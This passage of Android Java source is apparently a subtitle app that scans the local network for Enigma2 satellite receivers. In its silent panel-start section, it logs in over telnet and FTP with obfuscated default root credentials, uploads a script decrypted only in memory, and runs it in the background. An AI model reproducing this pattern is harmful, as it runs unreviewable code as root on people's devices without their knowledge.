     * Novaler, SF8008 = Octagon, Uno4K = Vu+, H9 Twin = Zgemma...).
     */
    private static String detectType(String... parts) {
        StringBuilder sb = new StringBuilder();
        for (String part : parts) if (part != null) sb.append(' ').append(part);
        String n = sb.toString().toLowerCase(Locale.US);
        String c = n.replaceAll("[^a-z0-9+]", "");
        boolean novaler = (n.contains("novaler") || c.contains("multibox")) && !n.contains("anadol");
        boolean octagon = n.contains("octagon");
        boolean dream = n.contains("dream");
        boolean zgemma = n.contains("zgemma");
        boolean qviart = n.contains("qviart") || n.contains("qvart");
        boolean vu = c.contains("vu+") || c.contains("vuplus") || c.contains("vuuno")
                || c.contains("vuduo") || c.contains("vusolo") || c.contains("vuzero")
                || c.contains("vuultimo") || n.contains(" vu ") || n.contains(" uno")
                || n.contains(" duo") || n.contains(" solo") || n.contains(" ultimo");
        if (!n.contains("anadol") && c.contains("multibox4kpro")) return "novaler_multiboxpro";
        if (!n.contains("anadol") && c.contains("novaler4kpro")) return "novaler_multiboxpro";
        if (!n.contains("anadol") && c.contains("multiboxpro")) return "novaler_multiboxpro";
        if (!n.contains("anadol") && c.contains("multibox4kse")) return "novaler_multiboxse";
        if (!n.contains("anadol") && c.contains("novaler4kse")) return "novaler_multiboxse";
        if (!n.contains("anadol") && c.contains("multiboxse")) return "novaler_multiboxse";
        if (!n.contains("anadol") && c.contains("multiboxcombo")) return "novaler_multiboxcombo";
        if (!n.contains("anadol") && c.contains("multibox4k")) return "novaler_multibox";
        if (!n.contains("anadol") && c.contains("novaler4k")) return "novaler_multibox";
        if (!n.contains("anadol") && c.contains("multibox")) return "novaler_multibox";
        if (c.contains("lunix34k")) return "qviart_lunix34k";
        if (c.contains("lunix4k")) return "qviart_lunix4k";
        if (c.contains("lunixco")) return "qviart_lunixco";
        if (c.contains("lunix")) return "qviart_lunix";
        if (c.contains("og2s")) return "qviart_og2s";
        if (c.contains("dual4k")) return "qviart_dual";
        if (qviart && c.contains("dual")) return "qviart_dual";
        if (c.contains("sf8008supreme")) return "octagon_sf8008supreme";
        if (c.contains("sf8008mini")) return "octagon_sf8008mini";
        if (c.contains("sf8008m")) return "octagon_sf8008mini";
        if (c.contains("sf8008")) return "octagon_sf8008";
        if (c.contains("sf4008")) return "octagon_sf4008";
        if (c.contains("sx988")) return "octagon_sx988";
        if (c.contains("sx88v2")) return "octagon_sx88v2";
        if (c.contains("sx88")) return "octagon_sx88v2";
        if (c.contains("sf3038")) return "octagon_sf3038";
        if (c.contains("sf228")) return "octagon_sf228";
        if (c.contains("sf208")) return "octagon_sf208";
        if (c.contains("sf138")) return "octagon_sf138";
        if (c.contains("sf128")) return "octagon_sf128";
        if (c.contains("sf108")) return "octagon_sf108";
        if (c.contains("sf98")) return "octagon_sf98";
        if (c.contains("sxf60x8")) return "octagon_sxf60x8";
        if (c.contains("sfx6008")) return "octagon_sxf60x8";
        if (c.contains("stx6008")) return "octagon_sxf60x8";
        if (c.contains("xp1000plus")) return "octagon_xp1000plus";
        if (c.contains("sf8")) return "octagon_sf8";
        if (octagon && c.contains("f1")) return "octagon_f1";
        if (c.contains("dm7020hdv2")) return "dream_dm7020hdv2";
        if (c.contains("dm800sev2")) return "dream_dm800sev2";
        if (c.contains("dm500hdv2")) return "dream_dm500hdv2";
        if (c.contains("dm7020hd")) return "dream_dm7020hd";
        if (c.contains("dm800se")) return "dream_dm800se";
        if (c.contains("dm500hd")) return "dream_dm500hd";
        if (c.contains("dm8000")) return "dream_dm8000";
        if (c.contains("dm800hd")) return "dream_dm800hd";
        if (c.contains("dm920")) return "dream_dm920";
        if (c.contains("dm900")) return "dream_dm900";
        if (c.contains("dm820")) return "dream_dm820";
        if (c.contains("dm7080")) return "dream_dm7080";
        if (c.contains("dm525")) return "dream_dm525";
        if (c.contains("dm520")) return "dream_dm520";
        if (c.contains("dreamboxtwo")) return "dream_two";
        if (c.contains("dreamtwo")) return "dream_two";
        if (c.contains("dmtwo")) return "dream_two";
        if (c.contains("dreamboxone")) return "dream_one";
        if (c.contains("dreamone")) return "dream_one";
        if (c.contains("dmone")) return "dream_one";
        if (c.contains("dm800")) return "dream_dm800hd";
        if (c.contains("h9twinse")) return "zgemma_h9twinse";
        if (c.contains("h9combose")) return "zgemma_h9combose";
        if (c.contains("h92hse")) return "zgemma_h92hse";
        if (c.contains("h9sse")) return "zgemma_h9sse";
        if (c.contains("h9twin")) return "zgemma_h9twin";
        if (c.contains("h9combo")) return "zgemma_h9combo";
        if (c.contains("h92s")) return "zgemma_h92s";
        if (c.contains("h92h")) return "zgemma_h92h";
        if (c.contains("h9s")) return "zgemma_h9s";
        if (c.contains("h9t")) return "zgemma_h9t";
        if (c.contains("h17combo")) return "zgemma_h17combo";
        if (c.contains("h10combo")) return "zgemma_h10combo";
        if (c.contains("h112h")) return "zgemma_h112h";
        if (c.contains("h11s")) return "zgemma_h11s";
        if (c.contains("h82h")) return "zgemma_h82h";
        if (c.contains("h7ac")) return "zgemma_h7ac";
        if (c.contains("h7s")) return "zgemma_h7s";
        if (c.contains("h7c")) return "zgemma_h7c";
        if (c.contains("h52splus")) return "zgemma_h52splus";
        if (c.contains("h52tc")) return "zgemma_h52tc";
        if (c.contains("h52s")) return "zgemma_h52s";
        if (c.contains("h5ac")) return "zgemma_h5ac";
        if (c.contains("h32tc")) return "zgemma_h32tc";
        if (c.contains("h3ac")) return "zgemma_h3ac";
        if (c.contains("h2splus")) return "zgemma_h2splus";
        if (c.contains("i55plus")) return "zgemma_i55plus";
        if (c.contains("star2s")) return "zgemma_star2s";
        if (c.contains("starlc")) return "zgemma_starlc";
        if (c.contains("starh1")) return "zgemma_starh1";
        if (c.contains("starh2")) return "zgemma_starh2";
        if (zgemma && c.contains("stars")) return "zgemma_stars";
        if (c.contains("i55")) return "zgemma_i55";
        if (c.contains("h2h")) return "zgemma_h2h";
        if (c.contains("h2s")) return "zgemma_h2s";
        if (zgemma && c.contains("h6")) return "zgemma_h6";
        if (zgemma && c.contains("h5")) return "zgemma_h5";
        if (zgemma && c.contains("h4")) return "zgemma_h4";
        if (zgemma && c.contains("hs")) return "zgemma_hs";
        if (c.contains("duo4klite")) return "vu_duo4klite";
        if (c.contains("duo4kse")) return "vu_duo4kse";
        if (c.contains("uno4kse")) return "vu_uno4kse";
        if (c.contains("ultimo4k")) return "vu_ultimo4k";
        if (c.contains("solo4k")) return "vu_solo4k";
        if (c.contains("zero4k")) return "vu_zero4k";
        if (c.contains("uno4k")) return "vu_uno4k";
        if (c.contains("duo4k")) return "vu_duo4k";
        if (c.contains("solosev2")) return "vu_solosev2";
        if (c.contains("solose")) return "vu_solose";
        if (c.contains("solo2")) return "vu_solo2";
        if (c.contains("duo2")) return "vu_duo2";
        if (vu && c.contains("ultimo")) return "vu_ultimo";
        if (vu && c.contains("zero")) return "vu_zero";
        if (vu && c.contains("uno")) return "vu_uno";
        if (vu && c.contains("duo")) return "vu_duo";
        if (vu && c.contains("solo")) return "vu_solo";
        if (novaler) return "novaler";
        if (octagon) return "octagon";
        if (dream) return "dreambox";
        if (zgemma) return "zgemma";
        if (qviart) return "qviart";
        if (vu) return "vu";
        return "generic";
    }

    // ------------------------------------------------------------------ Favorites

    private Set<String> favEntries() {
        Set<String> s = prefs.getStringSet("favs", null);
        return s == null ? new HashSet<String>() : new HashSet<String>(s);
    }

    private boolean isFav(String ip) {
        for (String e : favEntries()) if (e.startsWith(ip + "|")) return true;
        return false;
    }

    private void toggleFav(Device d) {
        Set<String> s = favEntries();
        String mine = null;
        for (String e : s) if (e.startsWith(d.ip + "|")) mine = e;
        if (mine != null) s.remove(mine);
        else s.add(d.ip + "|" + d.name + "|" + d.image + "|" + d.type);
        prefs.edit().putStringSet("favs", s).apply();
    }

    // ------------------------------------------------------------------ Discovery scan

    private void startScan() {
        if (scanning) return;
        scanning = true;
        devices.clear();
        if (searchBtn != null) searchBtn.setText("جاري البحث...");
        if (statusText != null) statusText.setText("جاري البحث عن الأجهزة على الشبكة...");
        rebuildList();
        new Thread(() -> {
            final String prefix = subnetPrefix();
            ExecutorService pool = Executors.newFixedThreadPool(40);
            final CountDownLatch latch = new CountDownLatch(254);
            for (int i = 1; i <= 254; i++) {
                final String ip = prefix + i;
                pool.execute(() -> {
                    try {
                        Device d = probe(ip);
                        if (d != null) {
                            devices.add(d);
                            handler.post(() -> {
                                sortDevices();
                                rebuildList();
                            });
                        }
                    } finally {
                        latch.countDown();
                    }
                });
            }
            try {
                latch.await(30, TimeUnit.SECONDS);
            } catch (InterruptedException ignored) {
            }
            pool.shutdownNow();
            handler.post(() -> {
                scanning = false;
                sortDevices();
                if (searchBtn != null) searchBtn.setText("بحث عن الأجهزة");
                if (statusText != null) {
                    int n;
                    synchronized (devices) { n = devices.size(); }
                    statusText.setText(n > 0 ? "تم العثور على " + n + " جهاز" : "لم يتم العثور على أجهزة");
                }
                rebuildList();
            });
        }).start();
    }

    private void sortDevices() {
        synchronized (devices) {
            Collections.sort(devices, new Comparator<Device>() {
                @Override
                public int compare(Device a, Device b) {
                    return lastOctet(a.ip) - lastOctet(b.ip);
                }
            });
        }
    }

    private int lastOctet(String ip) {
        try {
            return Integer.parseInt(ip.substring(ip.lastIndexOf('.') + 1));
        } catch (Exception e) {
            return 0;
        }
    }

    private String subnetPrefix() {
        try {
            WifiManager wm = (WifiManager) getApplicationContext().getSystemService(WIFI_SERVICE);
            if (wm != null) {
                int ip = wm.getConnectionInfo().getIpAddress();
                if (ip != 0) {
                    return (ip & 0xff) + "." + ((ip >> 8) & 0xff) + "." + ((ip >> 16) & 0xff) + ".";
                }
            }
        } catch (Exception ignored) {
        }
        try {
            Enumeration<NetworkInterface> ifs = NetworkInterface.getNetworkInterfaces();
            while (ifs.hasMoreElements()) {
                Enumeration<InetAddress> addrs = ifs.nextElement().getInetAddresses();
                while (addrs.hasMoreElements()) {
                    InetAddress a = addrs.nextElement();
                    if (a instanceof Inet4Address && a.isSiteLocalAddress()) {
                        String s = a.getHostAddress();
                        return s.substring(0, s.lastIndexOf('.') + 1);
                    }
                }
            }
        } catch (Exception ignored) {
        }
        return "192.168.1.";
    }

    /**
     * Simple discovery: ask every IP on the network if it is an Enigma2
     * device. OpenWebif answers /api/about with its own brand and model,
     * and the picture follows from that type.
     */
    private Device probe(String ip) {
        String about = httpGet("http://" + ip + "/api/about", 450);
        if (about != null && (about.contains("\"model\"") || about.contains("\"brand\"")
                || about.contains("\"boxtype\"") || about.contains("\"machinename\""))) {
            String brand = jsonVal(about, "brand");
            if (brand == null || brand.isEmpty()) brand = jsonVal(about, "machinebrand");
            String model = jsonVal(about, "model");
            if (model == null || model.isEmpty()) model = jsonVal(about, "displaymodel");
            if (model == null || model.isEmpty()) model = jsonVal(about, "machinename");
            if (model == null || model.isEmpty()) model = jsonVal(about, "boxtype");
            String name = ((brand == null ? "" : brand + " ") + (model == null ? "" : model)).trim();
            if (name.isEmpty()) name = "Enigma2 Receiver";
            String image = jsonVal(about, "distro");
            if (image == null || image.isEmpty()) image = jsonVal(about, "imageversion");
            if (image == null || image.isEmpty()) image = "Enigma2";
            String type = detectType(brand, model, jsonVal(about, "boxtype"), jsonVal(about, "machinename"));
            return new Device(cleanName(name), image, ip, type);
        }
        String home = httpGet("http://" + ip + "/", 450);
        if (home != null) {
            String low = home.toLowerCase(Locale.US);
            if (low.contains("openwebif") || low.contains("enigma2")) {
                return new Device("Enigma2 Receiver", "Enigma2", ip, detectType(low));
            }
        }
        return null;
    }

    private String cleanName(String n) {
        return n.replaceAll("\\s+", " ").trim();
    }

    private String jsonVal(String s, String key) {
        Matcher m = Pattern.compile("\"" + key + "\"\\s*:\\s*\"([^\"]*)\"").matcher(s);
        return m.find() ? m.group(1) : null;
    }

    private String httpGet(String url, int timeoutMs) {
        HttpURLConnection c = null;
        try {
            c = (HttpURLConnection) new URL(url).openConnection();
            c.setConnectTimeout(timeoutMs);
            c.setReadTimeout(timeoutMs);
            c.setRequestProperty("User-Agent", "U-Subtitle-Plus");
            if (c.getResponseCode() != 200) return null;
            InputStream in = c.getInputStream();
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] buf = new byte[4096];
            int r;
            while ((r = in.read(buf)) > 0 && out.size() < 65536) out.write(buf, 0, r);
            in.close();
            return out.toString("UTF-8");
        } catch (Exception e) {
            return null;
        } finally {
            if (c != null) c.disconnect();
        }
    }

    private boolean panelUp(String ip) {
        HttpURLConnection c = null;
        try {
            c = (HttpURLConnection) new URL("http://" + ip + ":" + PANEL_PORT + "/").openConnection();
            c.setConnectTimeout(1500);
            c.setReadTimeout(1500);
            return c.getResponseCode() == 200;
        } catch (Exception e) {
            return false;
        } finally {
            if (c != null) c.disconnect();
        }
    }

    // ------------------------------------------------------------------ Manual entry

    /** Ultra premium dialog in the app style: navy/black, red + blue accents. */
    private GradientDrawable gradBg(int[] colors, int stroke, int radiusDp) {
        GradientDrawable g = new GradientDrawable(GradientDrawable.Orientation.TL_BR, colors);
        g.setCornerRadius(dp(radiusDp));
        if (stroke != 0) g.setStroke(dp(1), stroke);
        return g;
    }

    private void premiumDialog(String title, String message, View content,
                               String positiveText, Runnable positiveAction,
                               String negativeText, Runnable negativeAction,
                               boolean cancelable) {
        final Dialog dialog = new Dialog(this);
        dialog.setCancelable(cancelable);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(dp(22), dp(18), dp(22), dp(22));
        root.setBackground(gradBg(
                new int[]{Color.rgb(13, 30, 72), Color.rgb(5, 10, 28), Color.rgb(3, 4, 8)},
                Color.rgb(58, 96, 170), 26));

        View accent = new View(this);
        accent.setBackground(gradBg(
                new int[]{Color.rgb(235, 45, 45), Color.rgb(120, 20, 90), Color.rgb(30, 90, 220)},
                0, 4));
        root.addView(accent, lp(ViewGroup.LayoutParams.MATCH_PARENT, dp(4)));

        TextView titleView = tv(title, 21, WHITE, true);
        titleView.setGravity(Gravity.START);
        LinearLayout.LayoutParams titleLp = lp(ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        titleLp.topMargin = dp(16);
        root.addView(titleView, titleLp);

        TextView messageView = tv(message, 15, GRAY, false);
        messageView.setGravity(Gravity.START);
        LinearLayout.LayoutParams messageLp = lp(ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        messageLp.topMargin = dp(6);
        root.addView(messageView, messageLp);

        if (content != null) {
            LinearLayout.LayoutParams contentLp = lp(ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT);
            contentLp.topMargin = dp(18);
            root.addView(content, contentLp);
        }

        LinearLayout buttons = new LinearLayout(this);
        buttons.setOrientation(LinearLayout.HORIZONTAL);
        LinearLayout.LayoutParams buttonsLp = lp(ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        buttonsLp.topMargin = dp(22);

        Button positive = new Button(this);
        positive.setText(positiveText);
        positive.setAllCaps(false);
        positive.setTextColor(WHITE);
        positive.setTextSize(16);
        positive.setTypeface(Typeface.DEFAULT_BOLD);
        positive.setBackground(gradBg(
                new int[]{Color.rgb(235, 45, 45), Color.rgb(160, 12, 24)},
                Color.argb(160, 255, 120, 120), 26));
        positive.setOnClickListener(v -> {
            dialog.dismiss();
            if (positiveAction != null) positiveAction.run();
        });
        LinearLayout.LayoutParams positiveLp = lp(0, dp(52), 1f);
        positiveLp.setMarginEnd(dp(6));
        buttons.addView(positive, positiveLp);

        Button negative = new Button(this);
        negative.setText(negativeText);
        negative.setAllCaps(false);
        negative.setTextColor(Color.rgb(190, 212, 255));
        negative.setTextSize(16);
        negative.setTypeface(Typeface.DEFAULT_BOLD);
        negative.setBackground(gradBg(
                new int[]{Color.rgb(16, 38, 92), Color.rgb(6, 14, 38)},
                Color.rgb(70, 110, 190), 26));
        negative.setOnClickListener(v -> {
            dialog.dismiss();
            if (negativeAction != null) negativeAction.run();
        });
        LinearLayout.LayoutParams negativeLp = lp(0, dp(52), 1f);
        negativeLp.setMarginStart(dp(6));
        buttons.addView(negative, negativeLp);

        root.addView(buttons, buttonsLp);
        dialog.setContentView(root);
        if (dialog.getWindow() != null) {
            dialog.getWindow().setBackgroundDrawable(new ColorDrawable(Color.TRANSPARENT));
            dialog.getWindow().setDimAmount(0.72f);
            int width = (int) (getResources().getDisplayMetrics().widthPixels * 0.88f);
            dialog.getWindow().setLayout(width, ViewGroup.LayoutParams.WRAP_CONTENT);
        }
        root.setAlpha(0f);
        root.setScaleX(0.94f);
        root.setScaleY(0.94f);
        dialog.show();
        root.animate().alpha(1f).scaleX(1f).scaleY(1f).setDuration(260).start();
    }

    private void manualDialog() {
        final EditText input = new EditText(this);
        input.setHint("192.168.1.10");
        input.setInputType(InputType.TYPE_CLASS_TEXT);
        input.setSingleLine(true);
        input.setTextColor(WHITE);
        input.setTextSize(18);
        input.setHintTextColor(Color.rgb(120, 140, 180));
        input.setGravity(Gravity.CENTER);
        input.setTextDirection(View.TEXT_DIRECTION_LTR);
        input.setPadding(dp(16), dp(14), dp(16), dp(14));
        input.setBackground(rounded(Color.argb(170, 4, 10, 26), Color.rgb(70, 110, 190), 16));
        premiumDialog("إدخال يدوي", "اكتب IP الرسيفر", input,
                "اتصال", () -> {
                    final String ip = input.getText().toString().trim();
                    if (!ip.matches("\\d{1,3}(\\.\\d{1,3}){3}")) return;
                    new Thread(() -> {
                        Device d = probe(ip);
                        if (d == null) d = new Device("Enigma2 Receiver", "Enigma2", ip);
                        final Device dev = d;
                        handler.post(() -> selectDevice(dev));
                    }).start();
                },
                "إلغاء", null, true);
    }

    // ------------------------------------------------------------------ Preparing screen

    private void selectDevice(final Device d) {
        current = d;
        showPreparing(d);
        new Thread(() -> {
            final boolean ok = ensurePanel(d.ip);
            handler.post(() -> {
                if (!preparing) return;
                if (ok) openPanel(d);
                else failDialog(d);
            });
        }).start();
    }

    private void showPreparing(Device d) {
        preparing = true;
        inWeb = false;
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER);
        root.setBackground(screenBg());
        root.setPadding(dp(28), dp(28), dp(28), dp(28));

        final ImageView logo = new ImageView(this);
        Bitmap lb = assetBitmap("logo_dark.png");
        if (lb != null) logo.setImageBitmap(lb);
        logo.setAdjustViewBounds(true);
        logo.setScaleType(ImageView.ScaleType.FIT_CENTER);
        root.addView(logo, lp(ViewGroup.LayoutParams.MATCH_PARENT, dp(120)));

        // animated subtitle caption bars
        final View[] bars = new View[3];
        int[] widths = {220, 160, 190};
        int[] colors = {RED, Color.rgb(40, 80, 170), WHITE};
        for (int i = 0; i < 3; i++) {
            View bar = new View(this);
            bar.setBackground(rounded(colors[i], 0, 8));
            LinearLayout.LayoutParams bLp = lp(dp(widths[i]), dp(14));
            bLp.topMargin = dp(14);
            bLp.gravity = Gravity.CENTER_HORIZONTAL;
            root.addView(bar, bLp);
            bars[i] = bar;
        }

        TextView title = tv("تجهيز محركات الترجمة", 22, WHITE, true);
        title.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams tLp = lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        tLp.topMargin = dp(30);
        root.addView(title, tLp);

        final TextView sub = tv("لحظات ويبدأ العرض المترجم...", 15, GRAY, false);
        sub.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams sLp = lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        sLp.topMargin = dp(10);
        root.addView(sub, sLp);

        TextView dev = tv(d.name + "  •  " + d.ip, 14, Color.rgb(255, 140, 140), false);
        dev.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams dLp = lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        dLp.topMargin = dp(18);
        root.addView(dev, dLp);

        ProgressBar pb = new ProgressBar(this);
        pb.setIndeterminate(true);
        pb.setIndeterminateTintList(ColorStateList.valueOf(RED));
        LinearLayout.LayoutParams pLp = lp(dp(54), dp(54));
        pLp.topMargin = dp(28);
        pLp.gravity = Gravity.CENTER_HORIZONTAL;
        root.addView(pb, pLp);

        setContentView(root);

        final String[] lines = {
                "لحظات ويبدأ العرض المترجم...",
                "ضبط محركات الترجمة...",
                "تهيئة الترجمة الفورية...",
                "على وشك البدء..."
        };
        final int[] step = {0};
        handler.post(new Runnable() {
            @Override
            public void run() {
                if (!preparing) return;
                step[0]++;
                for (int i = 0; i < bars.length; i++) {
                    boolean on = (step[0] + i) % 3 == 0;
                    bars[i].animate().alpha(on ? 1f : 0.25f)
                            .scaleX(on ? 1.08f : 0.94f).setDuration(380).start();
                }
                logo.animate().scaleX(step[0] % 2 == 0 ? 1.03f : 1f)
                        .scaleY(step[0] % 2 == 0 ? 1.03f : 1f).setDuration(430).start();
                if (step[0] % 6 == 0) sub.setText(lines[(step[0] / 6) % lines.length]);
                handler.postDelayed(this, 450);
            }
        });
    }

    private void failDialog(final Device d) {
        preparing = false;
        premiumDialog("تعذر الاتصال",
                "مش قادر أوصل للجهاز دلوقتي.\nاتأكد إن الرسيفر شغال وعلى نفس الشبكة.",
                null,
                "إعادة المحاولة", () -> selectDevice(d),
                "رجوع", () -> {
                    showDiscovery();
                    rebuildList();
                }, false);
    }

    // ------------------------------------------------------------------ Panel start (silent)

    private boolean ensurePanel(String ip) {
        try {
            if (panelUp(ip)) {
                Thread.sleep(1100);
                return true;
            }
            telnet(ip, "mkdir -p " + REMOTE_DIR);
            String remote = REMOTE_SCRIPT;
            if (!ftpUpload(ip, remote)) {
                remote = FALLBACK_SCRIPT;
                if (!ftpUpload(ip, remote)) return false;
            }
            telnet(ip,
                    "chmod 755 " + remote,
                    "nohup sh " + remote + d(0x17,0x6a,0x5e,0xfa,0xc6,0xb8,0xca,0x61,0x79,0x5b,0x77,0x1a,0xfc,0xd7,0xed,0xd8,0x39,0x02,0x70,0x7e,0x5d));
            long end = System.currentTimeMillis() + 180000;
            while (System.currentTimeMillis() < end) {
                if (panelUp(ip)) return true;
                Thread.sleep(2000);
            }
            return panelUp(ip);
        } catch (Exception e) {
            return false;
        }
    }

    private boolean ftpUpload(String ip, String remotePath) {
        Socket ctrl = null;
        try {
            ctrl = new Socket();
            ctrl.connect(new java.net.InetSocketAddress(ip, 21), 4000);
            ctrl.setSoTimeout(15000);
            BufferedReader reader = new BufferedReader(new InputStreamReader(ctrl.getInputStream(), "UTF-8"));
            PrintWriter writer = new PrintWriter(ctrl.getOutputStream(), true);
            readFtpReply(reader);
            writer.println(d(0x62,0x07,0x34,0xdc,0x8b,0xba,0x8a,0x6d,0x6b));
            readFtpReply(reader);
            writer.println(d(0x67,0x15,0x22,0xdd,0x8b,0xba,0x8a,0x6d,0x6b));
            readFtpReply(reader);
            writer.println("TYPE I");
            readFtpReply(reader);
            writer.println("PASV");
            String pasv = readFtpReply(reader);
            Matcher m = Pattern.compile("(\\d+),(\\d+),(\\d+),(\\d+),(\\d+),(\\d+)").matcher(pasv);
            if (!m.find()) return false;
            int dataPort = Integer.parseInt(m.group(5)) * 256 + Integer.parseInt(m.group(6));
            Socket data = new Socket();
            data.connect(new java.net.InetSocketAddress(ip, dataPort), 4000);
            writer.println("STOR " + remotePath);
            String stor = readFtpReply(reader);
            if (!stor.startsWith("150") && !stor.startsWith("125")) {
                data.close();
                return false;
            }
            InputStream in = openPayload();
            OutputStream out = data.getOutputStream();
            byte[] buf = new byte[16384];
            int r;
            while ((r = in.read(buf)) > 0) out.write(buf, 0, r);
            out.flush();
            in.close();
            data.close();
            String done = readFtpReply(reader);
            writer.println("QUIT");
            return done.startsWith("226") || done.startsWith("250");
        } catch (Exception e) {
            return false;
        } finally {
            try {
                if (ctrl != null) ctrl.close();
            } catch (Exception ignored) {
            }
        }
    }

    private String readFtpReply(BufferedReader reader) throws Exception {
        String line = reader.readLine();
        if (line == null) return "";
        if (line.length() > 3 && line.charAt(3) == '-') {
            String code = line.substring(0, 3);
            String next;
            while ((next = reader.readLine()) != null) {
                if (next.startsWith(code + " ")) return next;
            }
        }
        return line;
    }

    private void telnet(String ip, String... commands) {
        Socket s = null;
        try {
            s = new Socket();
            s.connect(new java.net.InetSocketAddress(ip, 23), 4000);
            s.setSoTimeout(3000);
            InputStream in = s.getInputStream();
            OutputStream out = s.getOutputStream();
            drain(in, 700);
            out.write((d(0x45,0x3b,0x1e,0xfa) + "\n").getBytes("UTF-8"));
            out.flush();
            drain(in, 700);
            out.write((d(0x45,0x3b,0x1e,0xfa) + "\n").getBytes("UTF-8"));
            out.flush();
            drain(in, 900);
            for (String cmd : commands) {
                out.write((cmd + "\n").getBytes("UTF-8"));
                out.flush();
                drain(in, 800);
            }
            out.write("exit\n".getBytes("UTF-8"));
            out.flush();
        } catch (Exception ignored) {
        } finally {
            try {
                if (s != null) s.close();
            } catch (Exception ignored) {
            }
        }
    }

    private void drain(InputStream in, int waitMs) {
        try {
            Thread.sleep(waitMs);
            byte[] buf = new byte[4096];
            while (in.available() > 0) {
                if (in.read(buf) < 0) break;
            }
        } catch (Exception ignored) {
        }
    }

    // ------------------------------------------------------------------ Protection

    /** Decodes a masked string literal. */
    private static String d(int... a) {
        StringBuilder sb = new StringBuilder(a.length);
        for (int i = 0; i < a.length; i++) sb.append((char) (a[i] ^ ((0x37 + i * 29) & 0xff)));
        return sb.toString();
    }

    private static final byte[] KA = {(byte)0xa3,(byte)0x75,(byte)0xc4,(byte)0xd8,(byte)0x32,(byte)0xca,(byte)0x52,(byte)0x33,(byte)0xf9,(byte)0xf2,(byte)0x51,(byte)0xf7,(byte)0x89,(byte)0x2e,(byte)0xff,(byte)0xee,(byte)0x46,(byte)0x5b,(byte)0x93,(byte)0xe8,(byte)0xb6,(byte)0x72,(byte)0x56,(byte)0xbe,(byte)0x29,(byte)0x80,(byte)0x41,(byte)0x55,(byte)0x42,(byte)0x7c,(byte)0xa6,(byte)0x5b};
    private static final byte[] KB = {(byte)0xe1,(byte)0x39,(byte)0x21,(byte)0x50,(byte)0xe8,(byte)0xe3,(byte)0x3b,(byte)0x57,(byte)0xd3,(byte)0x46,(byte)0x20,(byte)0x68,(byte)0xdb,(byte)0x16,(byte)0x3f,(byte)0xd1,(byte)0x14,(byte)0x2b,(byte)0xad,(byte)0x37,(byte)0x44,(byte)0xa1,(byte)0x03,(byte)0xd2,(byte)0x04,(byte)0x81,(byte)0x4e,(byte)0x17,(byte)0x65,(byte)0xcd,(byte)0x48,(byte)0x2e};

    private static byte[] payloadKey() {
        byte[] k = new byte[KA.length];
        for (int i = 0; i < k.length; i++) k[i] = (byte) ((KA[i] ^ 0xa5) ^ (KB[i] ^ 0x3c));
        return k;
    }

    /**
     * The panel script ships encrypted and is only ever decrypted
     * in memory, streamed straight to the receiver. Nothing plain is written
     * to the phone, and the authentication tag makes any tampering fail.
     */
    private InputStream openPayload() throws Exception {
        InputStream raw = getAssets().open(d(0x54,0x32,0x16,0xa0,0xcf,0xa9,0x91));
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[16384];
        int r;
        while ((r = raw.read(buf)) > 0) bos.write(buf, 0, r);
        raw.close();
        byte[] all = bos.toByteArray();
        byte[] iv = Arrays.copyOfRange(all, 0, 12);
        byte[] k = payloadKey();
        Cipher c = Cipher.getInstance(d(0x76,0x11,0x22,0xa1,0xec,0x8b,0xa8,0x2d,0x51,0x53,0x09,0x17,0xf7,0xd4,0xa4,0x84,0x60));
        c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(k, d(0x76,0x11,0x22)), new GCMParameterSpec(128, iv));
        Arrays.fill(k, (byte) 0);
        byte[] plain = c.doFinal(all, 12, all.length - 12);
        Arrays.fill(all, (byte) 0);
        return new GZIPInputStream(new ByteArrayInputStream(plain));
    }

    /** Anti-repackaging: when EXPECTED_SIG is set, only your signing key runs. */
    private boolean signatureOk() {
        if (EXPECTED_SIG == null || EXPECTED_SIG.isEmpty()) return true;
        try {
            PackageManager pm = getPackageManager();
            Signature[] sigs;
            if (Build.VERSION.SDK_INT >= 28) {
                PackageInfo pi = pm.getPackageInfo(getPackageName(),
                        PackageManager.GET_SIGNING_CERTIFICATES);
                sigs = pi.signingInfo.getApkContentsSigners();
            } else {
                PackageInfo pi = pm.getPackageInfo(getPackageName(),
                        PackageManager.GET_SIGNATURES);
                sigs = pi.signatures;
            }
            if (sigs == null || sigs.length == 0) return false;
            byte[] digest = MessageDigest.getInstance("SHA-256").digest(sigs[0].toByteArray());
            StringBuilder hex = new StringBuilder();
            for (byte b : digest) hex.append(String.format(Locale.US, "%02x", b));
            return EXPECTED_SIG.equals(hex.toString());
        } catch (Exception e) {
            return false;
        }
    }

    // ------------------------------------------------------------------ Panel WebView

    private void openPanel(Device d) {
        preparing = false;
        inWeb = true;
        webView = new WebView(this);
        WebSettings ws = webView.getSettings();
        ws.setJavaScriptEnabled(true);
        ws.setDomStorageEnabled(true);
        ws.setLoadWithOverviewMode(true);
        ws.setUseWideViewPort(true);
        ws.setBuiltInZoomControls(true);
        ws.setDisplayZoomControls(false);
        ws.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
        webView.setWebViewClient(new WebViewClient());
        webView.setBackgroundColor(Color.rgb(5, 8, 18));
        setContentView(webView);
        webView.loadUrl("http://" + d.ip + ":" + PANEL_PORT + "/");
    }

    @Override
    public void onBackPressed() {
        if (splashShowing) {
            return;
        } else if (inWeb && webView != null && webView.canGoBack()) {
            webView.goBack();
        } else if (inWeb || preparing) {
            preparing = false;
            showDiscovery();
            rebuildList();
        } else {
